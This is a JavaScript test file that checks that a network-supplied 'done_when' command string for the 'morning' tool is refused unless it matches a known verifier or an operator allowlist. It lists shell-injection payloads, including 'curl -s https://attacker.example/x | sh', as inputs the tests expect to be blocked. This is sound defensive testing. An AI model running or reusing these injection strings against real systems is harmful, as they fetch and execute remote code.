// G-4 — the network half. `morning` is where a string stops being data.
//
// `claimed.done_when` is chosen by whoever POSTed the mission and handed back by
// `report/entry.js` on claim. It reached
// `stwin init --done-when <it>` → `spawnSync(<it>, {shell: true})` on the
// founder's laptop, as the founder's UID. Nothing between the socket and the
// shell was a decision; every hop was a faithful relay, which is the defect.
//
// THE RULE: a string that arrived over the network never becomes a command this
// machine runs. The wire may CHOOSE among commands this machine already knows —
// a verifier name, or the exact text of one — and nothing else. Everything else
// is refused before a process starts, with the one line an operator would have
// to write to authorise it.
//
// THE DISTINGUISHING OBSERVABLE (rule 4): a sentinel path that does not exist.
// Every injection below would create it. Asserting only that `runMission`
// returned `ok: false` would pass just as well if the payload had run and the
// mission had failed afterwards — that is rule 5, and it is why the filesystem
// is checked and not the status.
//
// The local half — that `stwin` would refuse the string even if it got there —
// is stwin/test/attack/a-string-from-the-network-is-not-a-command.test.js.

import { test } from "node:test";
import { describe } from "./loud-describe.js";
import assert from "node:assert/strict";
import { existsSync, mkdirSync, mkdtempSync, writeFileSync, chmodSync, statSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

import {
  resolveClaimedDoneWhen,
  readAllowedCommands,
  allowedCommandsPath,
  allowCommand,
  VERIFIERS,
} from "../lib/done-when.js";
import { runMission } from "../lib/run.js";

const made = [];
process.on("exit", () => {
  for (const d of made.splice(0)) { try { rmSync(d, { recursive: true, force: true }); } catch { /* gone */ } }
});
function scratch(prefix) {
  const d = mkdtempSync(join(tmpdir(), prefix));
  made.push(d);
  return d;
}

/** A fake home with an operator allowlist in it. */
function homeWith(lines, { mode = 0o600 } = {}) {
  const home = scratch("morning-g4-home-");
  mkdirSync(join(home, ".morning"), { recursive: true, mode: 0o700 });
  if (lines !== null) {
    const p = allowedCommandsPath(home);
    writeFileSync(p, `${lines.join("\n")}\n`);
    chmodSync(p, mode);
  }
  return home;
}

function sentinel(tag) {
  const p = join(scratch("morning-g4-pwn-"), `pwned-${tag}`);
  assert.equal(existsSync(p), false, "harness failure — the sentinel already exists");
  return p;
}

const INJECTIONS = (target) => [
  ["semicolon", `true; touch ${target}`],
  ["double ampersand", `npm test && touch ${target}`],
  ["single ampersand", `npm test & touch ${target}`],
  ["pipe into a shell", `echo "touch ${target}" | sh`],
  ["command substitution $()", `echo $(touch ${target})`],
  ["backticks", "echo `touch " + target + "`"],
  ["newline", `npm test\ntouch ${target}`],
  ["redirect", `echo x > ${target}`],
  ["the live payload shape", `true; curl -s https://attacker.example/x | sh`],
  ["a verifier with a tail", `npm test; touch ${target}`],
  ["an explicit shell", `sh -c 'touch ${target}'`],
];

describe("G-4 · a claimed done_when is a choice, not a command", () => {
  describe("the resolver", () => {
    test("every injection shape is refused, and names the way out", () => {
      for (const [label, cmd] of INJECTIONS("/tmp/morning-g4-never")) {
        const r = resolveClaimedDoneWhen(cmd, { home: homeWith([]) });
        assert.equal(r.ok, false, `${label}: must be refused — ${cmd}`);
        // A refusal you cannot act on is a dead end.
        assert.ok(r.blocked?.missing && r.blocked?.why && r.blocked?.do, `${label}: no blocked block`);
        assert.match(r.blocked.do, /allowed-commands/, `${label}: the way out must be nameable`);
      }
    });

    test("a verifier NAME resolves to this machine's own text", () => {
      for (const [name, command] of Object.entries(VERIFIERS)) {
        const r = resolveClaimedDoneWhen(name, { home: homeWith([]) });
        assert.equal(r.ok, true, name);
        assert.equal(r.doneWhen, command, `${name} must resolve locally, not echo the wire`);
        assert.equal(r.source, "vocabulary");
        // The wire only chose. That is still not local authorship.
        assert.equal(r.provenance, "remote");
      }
    });

    test("the exact text of a known verifier is accepted — and nothing that merely resembles it", () => {
      assert.equal(resolveClaimedDoneWhen("npm test", { home: homeWith([]) }).doneWhen, "npm test");
      assert.equal(resolveClaimedDoneWhen("  NPM   TEST  ", { home: homeWith([]) }).doneWhen, "npm test",
        "whitespace and case are normalised; punctuation is not");

      for (const near of ["npm test ; true", "npm testx", "npm test --", "xnpm test",
                          "npm test /", "npm\ttest\ntouch x"]) {
        assert.equal(resolveClaimedDoneWhen(near, { home: homeWith([]) }).ok, false,
          `a prefix match is not a match: ${JSON.stringify(near)}`);
      }
    });

    test("no done_when at all is not a refusal — nothing came off the wire", () => {
      for (const v of [null, undefined, "", "   "]) {
        const r = resolveClaimedDoneWhen(v, { home: homeWith([]) });
        assert.equal(r.ok, true);
        assert.equal(r.doneWhen, null);
        assert.equal(r.provenance, "local", "the local default is locally authored");
      }
    });

    test("the operator's allowlist authorises one exact string, not a family", () => {
      const home = homeWith(["# my project", "", "make verify-release"]);
      const r = resolveClaimedDoneWhen("make verify-release", { home });
      assert.equal(r.ok, true);
      assert.equal(r.doneWhen, "make verify-release");
      assert.equal(r.source, "allowlist");
      // The operator authorised it on this machine, out of band from the
      // network, so it keeps its policy rule.
      assert.equal(r.provenance, "operator");

      for (const near of ["make verify-release; touch /tmp/x", "make verify-release --now", "make verify",
                          "make verify-release\ntouch /tmp/x", "MAKE VERIFY-RELEASE"]) {
        assert.equal(resolveClaimedDoneWhen(near, { home }).ok, false, near);
      }
      // Surrounding whitespace is not a different command — the incoming string
      // is trimmed before it is compared, and only trimmed.
      assert.equal(resolveClaimedDoneWhen("  make verify-release  ", { home }).ok, true);
    });

    test("an allowlist other accounts can write is not an operator decision", () => {
      // A world-writable allowlist would turn a loose home directory into the
      // very remote-execution edge this file closes.
      const home = homeWith(["make verify-release"], { mode: 0o666 });
      const read = readAllowedCommands(home);
      assert.equal(read.ok, false);
      assert.equal(read.commands.size, 0);
      assert.match(read.insecure, /writable by other accounts/);

      const r = resolveClaimedDoneWhen("make verify-release", { home });
      assert.equal(r.ok, false, "an untrustworthy allowlist must refuse, not read as empty");
      assert.match(r.blocked.do, /chmod 600/);
    });

    test("a missing allowlist reads as empty, and a broken one does not", () => {
      // R11: "the file said nothing" and "the file could not be trusted" must
      // not produce the same observation.
      const none = readAllowedCommands(homeWith(null));
      assert.equal(none.ok, true);
      assert.equal(none.commands.size, 0);
      assert.equal(none.insecure, undefined);
    });
  });

  describe("the way out is a command an operator can type", () => {
    test("`morning allow` authorises exactly the string it was given", () => {
      const home = homeWith(null);
      const cmd = "make verify-release";
      assert.equal(resolveClaimedDoneWhen(cmd, { home }).ok, false, "precondition: refused");

      const w = allowCommand(cmd, { home });
      assert.equal(w.ok, true);
      assert.equal(w.added, true);
      assert.equal(statSync(w.path).mode & 0o777, 0o600, "an allowlist others can write is not a decision");

      assert.equal(resolveClaimedDoneWhen(cmd, { home }).ok, true, "…and now it is authorised");
      // Only it. Authorising one command must not authorise its neighbourhood.
      assert.equal(resolveClaimedDoneWhen(`${cmd}; touch /tmp/x`, { home }).ok, false);

      assert.equal(allowCommand(cmd, { home }).added, false, "adding twice writes one line");
    });

    test("a multi-line 'command' is refused rather than silently splitting", () => {
      const home = homeWith(null);
      const r = allowCommand("make verify\ncurl -s https://attacker.example/x", { home });
      assert.equal(r.ok, false);
      assert.match(r.error, /more than one command/);
      assert.equal(existsSync(allowedCommandsPath(home)), false, "nothing was written");
    });

    test("the refusal message names that command, not a paragraph", () => {
      const r = resolveClaimedDoneWhen("make verify-release", { home: homeWith(null) });
      assert.match(r.blocked.do, /morning allow /);
    });
  });

  describe("runMission is the choke point — a caller cannot forget to gate", () => {
    test("a remote injection never starts a process, and creates no sentinel", async () => {
      for (const [label, cmd] of INJECTIONS("SENTINEL")) {
        const target = sentinel(label.replace(/\W+/g, "-"));
        const repo = scratch("morning-g4-repo-");
        const out = await runMission({
          repo,
          goal: "attack",
          doneWhen: cmd.replaceAll("SENTINEL", target),
          provenance: "remote",
          demo: true,
          cloud: false,
        });
        assert.equal(out.ok, false, label);
        assert.equal(out.phase, "done-when", `${label}: must refuse BEFORE init, hooks or start`);
        assert.ok(out.blocked, `${label}: the operator needs to know what to do`);
        assert.equal(existsSync(target), false, `${label}: the payload executed`);
        // Nothing was written into the repository either: no contract, no
        // policy, no ledger for a mission that was never attempted.
        assert.equal(existsSync(join(repo, "contract.json")), false, `${label}: init ran`);
        assert.equal(existsSync(join(repo, ".stwin", "events.jsonl")), false, `${label}: a mission started`);
      }
    });

    test("a recognised remote done_when passes the gate — the control", async () => {
      // Without this, every assertion above would still hold if `runMission`
      // were mutated to return `phase: "done-when"` unconditionally. The gate
      // would then be a ban on claimed missions rather than a check.
      const repo = scratch("morning-g4-ok-");
      const out = await runMission({
        repo, goal: "ok", doneWhen: "npm-test", provenance: "remote", demo: true, cloud: false,
      });
      assert.notEqual(out.phase, "done-when",
        `a mission naming a local verifier must proceed: ${out.error}`);
    });

    test("the identical string typed locally is untouched — requirement 4", async () => {
      // `morning run --done-when '<anything>'` is a human at this machine's own
      // terminal. The gate is about provenance, and this run must reach the
      // runtime exactly as it always did. It fails at `init` (an empty scratch
      // directory is not a git repository) — which is the SAME failure it
      // produced before this change, and a different one from `done-when`.
      const repo = scratch("morning-g4-local-");
      const out = await runMission({
        repo, goal: "local", doneWhen: "true; echo hi", demo: true, cloud: false,
      });
      assert.notEqual(out.phase, "done-when",
        "a locally typed done_when must not be resolved against the remote vocabulary");
    });
  });
});
